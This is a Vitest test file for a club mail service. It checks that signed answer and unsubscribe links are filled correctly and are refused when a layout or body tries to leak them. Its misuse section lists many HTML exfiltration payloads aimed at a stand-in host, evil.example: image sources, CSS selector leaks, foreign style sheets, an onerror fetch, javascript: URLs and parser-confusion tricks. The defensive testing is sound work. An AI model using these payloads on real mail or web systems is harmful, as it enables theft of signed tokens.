// The signed links of a personal mail, through the real sanitiser, layout and send loop.
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';

import { beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('../auth/email-templates', () => ({
  getAppEmailConfig: vi.fn(async () => ({ appName: 'Seeclub', appDomain: 'app.example.org', contactEmail: 'info@example.org' })),
}));
vi.mock('../srv/sentry', () => ({ reportToSentry: vi.fn(async () => undefined) }));
vi.mock('firebase-functions/v2', () => ({ logger: { info: vi.fn(), error: vi.fn(), warn: vi.fn(), debug: vi.fn() }, setGlobalOptions: vi.fn() }));

import { type MailJobDoc, sendPersonal } from './mail-job';
import { ANSWER_LINK_LABEL, ANSWER_URL_PLACEHOLDER, UNSUBSCRIBE_URL_PLACEHOLDER } from './personal-mail.logic';
import { composeBody, type TemplateReader } from './render-email';

const ANSWER = 'https://fn.example/answer?m=1&p=a&s=SIGNED-ANSWER';
const UNSUBSCRIBE = 'https://fn.example/off?p=a&s=SIGNED-OFF';
const inHtml = (url: string) => url.replace(/&/g, '&amp;');
const BUTTON = `<div style="padding:4px 0 0 0;"><a href="${ANSWER_URL_PLACEHOLDER}" target="_blank" style="color:#ffffff;">${ANSWER_LINK_LABEL}</a></div>`;
const EVIL = 'https://evil.example/?u=';

interface Mail { html: string; text?: string }
let sent: Mail[] = [];
beforeEach(() => { sent = []; });

async function send(job: Partial<MailJobDoc>, layout: { html?: string; text?: string } = {}): Promise<Mail> {
  const read: TemplateReader = async (okey) => okey.startsWith('email-layout')
    ? {
      doc: { kind: 'emailLayout', tenants: ['scs'], currentVersion: 1 },
      version: { status: 'published', subject: '', html: layout.html ?? '<div>{{{content}}}</div>', text: layout.text ?? '{{{content}}}' } as never,
    }
    : {};
  await sendPersonal(
    { ref: { update: async () => undefined } },
    {
      tenants: ['scs'], to: ['info@scs.ch'], subject: 's', body: '<p>Hallo</p>', blocks: ['answer', 'unsubscribe'],
      answerEvents: [{ name: 'GV', when: '01.12.2026' }],
      personal: [{ to: 'a@scs.ch', answerUrl: ANSWER, unsubscribeUrl: UNSUBSCRIBE }], ...job,
    },
    'scs', 'app@scs.ch', 'mailtrap_api', [], { sent: 0 },
    {
      now: () => 0, pauseMs: 0,
      compose: (tenantId, input) => composeBody(tenantId, input, read),
      send: (async (_provider: string, mail: Mail) => { sent.push(mail); }) as never,
    },
  );
  return sent[0];
}

function expectBothLinks(mail: Mail): void {
  expect(mail.html).toContain(`<a href="${inHtml(ANSWER)}"`);
  expect(mail.html).toContain(`<a href="${inHtml(UNSUBSCRIBE)}"`);
  expect(mail.text).toContain(`An- oder abmelden (${ANSWER})`);
  expect(mail.text).toContain(`Newsletter abbestellen (${UNSUBSCRIBE})`);
  expect(mail.html + mail.text).not.toContain('.invalid');
}

describe('legitimate use', () => {
  it('fills the links of both blocks, in html and text', async () => expectBothLinks(await send({})));

  it('fills every Anmeldung block of the body', async () => {
    const mail = await send({ body: `<p>a</p>${BUTTON}<p>b</p>${BUTTON}` });
    expectBothLinks(mail);
    expect(mail.html.split(inHtml(ANSWER))).toHaveLength(3);
    expect(mail.text?.split(ANSWER)).toHaveLength(3);
  });

  it.each([
    ['a document with a style block and a comment', '<!DOCTYPE html><html><head><title>x</title><style>a{color:red}</style></head><body><!-- it\'s --><table><tr><td>{{{content}}}</td></tr></table></body></html>'],
    ['Outlook conditions around the content', '<!--[if mso]><table><tr><td><![endif]--><!--[if !mso]><!--><div><!--<![endif]-->{{{content}}}<!--[if !mso]><!--></div><!--<![endif]--><!--[if mso]></td></tr></table><![endif]-->'],
    ['a copy of the content for Outlook', '<!--[if mso]><table><tr><td>{{{content}}}</td></tr></table><![endif]--><!--[if !mso]><!--><div>{{{content}}}</div><!--<![endif]-->'],
    ['usual style rules and web fonts', '<head><link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter"><style>@import url("https://fonts.googleapis.com/css?family=Lato:400,700"); @font-face{font-family:X;src:url(https://club.ch/x.woff2)} a[x-apple-data-detectors]{color:inherit} a[href^="tel"]{color:red} div[class*="col"]{width:100%}</style></head>{{{content}}}'],
    ['an inline drawing and a noscript', '<svg viewBox="0 0 1 1"><title>Logo</title><path d="M0 0"/></svg><noscript><p>x</p></noscript>{{{content}}}'],
    ['the Outlook head that MJML writes', '<head><!--[if mso]><noscript><xml><o:OfficeDocumentSettings><o:AllowPNG/></o:OfficeDocumentSettings></xml></noscript><![endif]--><!--[if lte mso 11]><style type="text/css">.x { width:100% !important; }</style><![endif]--></head>{{{content}}}'],
    ['revealed conditions, loose attributes and a lone <', '<?xml version="1.0"?><![if !mso]><table width=100% border="0"cellpadding=0 hidden><tr><td nowrap>1 < 2 & 3 <br/><img src=https://club.ch/a/ alt = "a > b" /></td></tr></table><![endif]>{{{content}}}'],
    ['other spellings of Outlook conditions', '<!--[if (gte mso 9)|(IE)]><table><tr><td><![endif]--><!--[IF !mso]><!-- --><div><!-- <![endif]--><!--[if !mso]> <!---->{{{content}}}<!--<![endif]--></div><!--[if mso]></td></tr></table><![endif] -->'],
  ])('keeps the mail of a layout with %s', async (_name, html) => {
    const mail = await send({}, { html });
    expectBothLinks(mail);
    expect(mail.html.split(inHtml(UNSUBSCRIBE))).toHaveLength(html.split('{{{content}}}').length);
  });
});

describe('the layouts a tenant starts with', () => {
  const file = (name: string) => readFileSync(resolve(__dirname, '../../../../scripts/email-templates', name), 'utf8');

  it.each(['journal', 'logo', 'plain', 'standard'])('layout-%s keeps its mail', async (name) => {
    expectBothLinks(await send({ body: `<p>Hallo</p>${BUTTON}` }, { html: file(`layout-${name}.html`), text: file(`layout-${name}.txt`) }));
  });
});

describe('misuse: no signed link leaves', () => {
  async function refused(job: Partial<MailJobDoc>, layout?: { html?: string; text?: string }): Promise<void> {
    await expect(send(job, layout)).rejects.toThrow();
    expect(sent).toEqual([]);
  }
  const PLACEHOLDERS = [['answer', ANSWER_URL_PLACEHOLDER], ['unsubscribe', UNSUBSCRIBE_URL_PLACEHOLDER]] as const;

  describe.each(PLACEHOLDERS)('the %s placeholder', (_name, placeholder) => {
    it.each([
      ['an image address', `<img src="${EVIL}${placeholder}">`],
      ['a longer link', `<a href="${EVIL}${placeholder}">x</a>`],
      ['a whole link that is not ours', `<a href="${placeholder}">x</a>`],
      ['visible text', `<p>${placeholder}</p>`],
    ])('as %s in the layout', (_case, html) => refused({}, { html: `{{{content}}}${html}` }));

    it('in the text half of the layout', () => refused({}, { text: `{{{content}}}\n${EVIL}${placeholder}` }));

    it.each([
      ['an image address', `<img src="${EVIL}${placeholder}">`],
      ['a longer link', `<a href="${EVIL}${placeholder}">x</a>`],
      ['visible text behind an address', `<p>${EVIL}${placeholder}</p>`],
      ['a link without a label behind an address', `<p>${EVIL}<a href="${placeholder}"></a></p>`],
    ])('as %s in the body', async (_case, html) => {
      await refused({ body: `<p>a</p>${html}` });
      await refused({ body: `<p>a</p>${BUTTON}${html}` });
    });
  });

  it.each([
    ['in a single-quoted address', `{{{content}}}<img src='${EVIL}{{{content}}}'>`],
    ['escaped in an address', `{{{content}}}<img src="${EVIL}{{content}}">`],
    ['in an address inside an Outlook condition', `{{{content}}}<!--[if mso]><img src='${EVIL}{{{content}}}'><![endif]-->`],
    ['behind a comment that a browser ends early', `<!-- --!><img src='${EVIL} -->{{{content}}}'>`],
    ['behind a CDATA section', `<![CDATA[ ><img src='${EVIL} ]]>{{{content}}}'>`],
    ['behind a raw text tag', `<noframes><i title="</noframes><img src='${EVIL}">{{{content}}}'>`],
    ['behind an end tag with an attribute', `</p x="><i t='"><img src='${EVIL}'>{{{content}}}'>`],
    ['behind a self-closed style', `<style/><i t="</style><img src='${EVIL}">{{{content}}}'>`],
    ['behind a title in a drawing', `<svg><title><img src='${EVIL}</title></svg>{{{content}}}'>`],
    ['behind a title in a select', `<select><title><img src='${EVIL}</title></select>{{{content}}}'>`],
    ['behind xmp', `<xmp><i t="</xmp><img src='${EVIL}">{{{content}}}'>`],
    ['behind a script', `<script><!--<script></script><i t="--></script><img src='${EVIL}">{{{content}}}'>`],
    ['next to a style that reads links', `<style>a[href*="s=ab"]{background:url(${EVIL}ab)}</style>{{{content}}}`],
    ['next to such a style, disguised', `<style>a[/**/\\68 ref*="s=ab"]{background:u\\72l(${EVIL}ab)}</style>{{{content}}}`],
    ['next to a foreign style sheet', `<style>@import "https://evil.example/a.css";</style>{{{content}}}`],
    ['next to a foreign style sheet beside a font', `<style>@import url(https://fonts.googleapis.com/css?family=A);@import url(https://fonts.googleapis.com.evil.example/a.css);</style>{{{content}}}`],
    ['next to a linked foreign style sheet', `<link rel="StyleSheet" href="https://evil.example/a.css">{{{content}}}`],
    ['next to such a style that shows a foreign image', `<style>a[href*="s=ab"] ~ img{display:block}</style>{{{content}}}`],
    ['next to such a style for Outlook', `<!--[if mso]><style>a[href*="s=ab"]{background:url(${EVIL}ab)}</style><![endif]-->{{{content}}}`],
    ['behind an empty comment', `<!--><img src='${EVIL} -->{{{content}}}'>`],
    ['behind a style in a noscript', `<noscript><style></noscript><img src='${EVIL}</style></noscript>{{{content}}}'>`],
    ['behind an empty declaration', `<!><img src='${EVIL}<!-- -->{{{content}}}'>`],
    ['behind an empty declaration that hides a tag', `<!><i t="><img src='${EVIL}">{{{content}}}'>`],
    ['behind a dashed declaration', `<!-><i t="><img src='${EVIL}">{{{content}}}'>`],
    ['behind a style with a loose slash', `<style/ ><i t="</style><img src='${EVIL}">{{{content}}}'>`],
    ['behind a title with a slash on its own line', `<title/\n><i t="</title><img src='${EVIL}">{{{content}}}'>`],
    ['behind a style that ends with a slash', `<style></style/><i t="</style><img src='${EVIL}">{{{content}}}'>`],
    ['behind a title that ends with a slash', `<title></title/><i t="</title><img src='${EVIL}">{{{content}}}'>`],
    ['behind a control character', `<style>\x1c/style><i t="</style><img src='${EVIL}">{{{content}}}'>`],
    ['next to an event handler', `<img src="x" onerror="fetch('${EVIL}'+document.links[0].href)">{{{content}}}`],
    ['next to a script address', `<a href=" java&#10;script:alert(1)">x</a>{{{content}}}`],
    ['next to a drawing that sets an address', `<svg><a><set attributeName="href" to="javascript:alert(1)"/></a></svg>{{{content}}}`],
    ['between the halves of an Outlook condition', `<!--[if mso]><img src='${EVIL}-->{{{content}}}<!--'><![endif]-->`],
    ['between such halves, other spelling', `<!-- [IF mso]><img src='${EVIL}-->{{{content}}}<!--'><![endif]-->`],
    ['behind the end of a condition in an attribute', `<!--[if !mso]><!--><i t="<![endif]--><img src='${EVIL}">{{{content}}}'><!--<![endif]-->`],
    ['behind the end of a condition in a style', `<![if !mso]><style>/*<![endif]><img src='${EVIL}*/</style>{{{content}}}'>`],
    ['next to a script address behind a control character', `<a href="&#1;javascript:alert(1)">x</a>{{{content}}}`],
  ])('the whole content %s', (_case, html) => refused({}, { html }));
});
